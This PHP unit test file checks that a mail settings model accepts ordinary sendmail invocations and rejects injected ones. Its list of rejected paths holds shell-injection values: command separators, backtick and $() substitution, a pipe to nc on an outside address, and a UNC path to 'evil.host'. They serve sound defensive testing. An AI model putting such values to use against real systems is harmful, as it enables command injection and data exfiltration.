<?php

namespace System\Tests\Models;

use System\Models\MailSetting;
use System\Tests\Bootstrap\TestCase;

/**
 * The sendmail path is handed to a shell by Symfony's SendmailTransport, so it may name a
 * sendmail compatible program and its delivery flags and nothing else.
 */
class MailSettingTest extends TestCase
{
    public static function validPaths(): array
    {
        return [
            ['/usr/sbin/sendmail -bs'],
            ['/usr/sbin/sendmail -t -i'],
            ['/usr/sbin/sendmail -oi -t'],
            ['/usr/sbin/sendmail -f sender@example.com'],
            ['/usr/sbin/sendmail -f sender@example.com -t'],
            ['/usr/bin/msmtp'],
            ['msmtp -t'],
            ['/usr/sbin/exim -t'],
            ['sendmail'],
            ['C:/tools/sendmail.exe -t'],
        ];
    }

    public static function rejectedPaths(): array
    {
        return [
            'command separator'   => ['/usr/sbin/sendmail -t; touch /tmp/pwn'],
            'conditional'         => ['/usr/sbin/sendmail -t && id'],
            'backticks'           => ['/usr/sbin/sendmail`id`'],
            'substitution'        => ['/usr/sbin/sendmail $(id)'],
            'pipe'                => ['/usr/sbin/sendmail -t | nc 1.2.3.4 9'],
            'newline'             => ["/usr/sbin/sendmail -t\ntouch /tmp/pwn"],
            'another program'     => ['/bin/sh -c id'],
            'unknown binary'      => ['/usr/sbin/notmail -t'],
            'unlisted flag'       => ['/usr/sbin/sendmail -t -X /tmp/log'],
            'unc path'            => ['//evil.host/share/sendmail -t'],
            'malformed -f'        => ['/usr/sbin/sendmail -f notanemail'],
        ];
    }

    /** @dataProvider validPaths */
    public function testALegitimateSendmailInvocationIsAccepted(string $path): void
    {
        $this->assertTrue(MailSetting::isValidSendmailPath($path), $path . ' should be accepted');
    }

    /** @dataProvider rejectedPaths */
    public function testAPathThatIsNotPlainlyASendmailInvocationIsRejected(string $path): void
    {
        $this->assertFalse(MailSetting::isValidSendmailPath($path), $path . ' should be rejected');
    }

    public function testSavingAHostileSendmailPathIsRefused(): void
    {
        $setting = new MailSetting();
        $setting->sendmail_path = '/usr/sbin/sendmail -t; touch /tmp/pwn';

        $this->expectException(\Winter\Storm\Exception\ValidationException::class);

        $setting->beforeValidate();
    }

    public function testSavingTheDefaultSendmailPathIsAllowed(): void
    {
        $setting = new MailSetting();
        $setting->sendmail_path = '/usr/sbin/sendmail -bs';

        $setting->beforeValidate();

        $this->assertSame('/usr/sbin/sendmail -bs', $setting->sendmail_path);
    }

    public function testAnEmptySendmailPathIsLeftAlone(): void
    {
        $setting = new MailSetting();
        $setting->sendmail_path = '';

        $setting->beforeValidate();

        $this->assertSame('', $setting->sendmail_path);
    }
}
